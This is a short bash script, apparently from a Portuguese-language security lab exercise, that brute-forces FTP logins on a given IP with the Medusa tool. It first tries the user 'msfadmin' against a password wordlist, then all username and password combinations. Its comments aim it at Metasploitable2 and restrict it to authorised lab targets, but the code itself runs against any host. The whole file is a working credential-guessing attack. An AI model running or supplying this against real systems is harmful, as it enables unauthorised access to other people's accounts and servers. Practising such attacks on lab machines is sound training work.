#!/usr/bin/env bash
#
# ftp_bruteforce.sh
# Cenario 1 - Forca bruta em FTP (Metasploitable2) com Medusa
#
# Uso: ./ftp_bruteforce.sh <IP_ALVO>
# Exemplo: ./ftp_bruteforce.sh 192.168.56.102
#
# Requer: medusa instalado no Kali Linux
# ATENCAO: use apenas contra alvos proprios/autorizados (laboratorio isolado).

set -euo pipefail

TARGET="${1:?Informe o IP do alvo. Ex: ./ftp_bruteforce.sh 192.168.56.102}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORDLISTS_DIR="$SCRIPT_DIR/../wordlists"

echo "[*] Alvo: $TARGET"
echo "[*] Testando usuario fixo 'msfadmin' com lista de senhas..."
medusa -h "$TARGET" -u msfadmin -P "$WORDLISTS_DIR/passwords.txt" -M ftp -t 4

echo
echo "[*] Testando combinacao usuarios x senhas..."
medusa -h "$TARGET" -U "$WORDLISTS_DIR/usernames.txt" -P "$WORDLISTS_DIR/passwords.txt" -M ftp -t 4
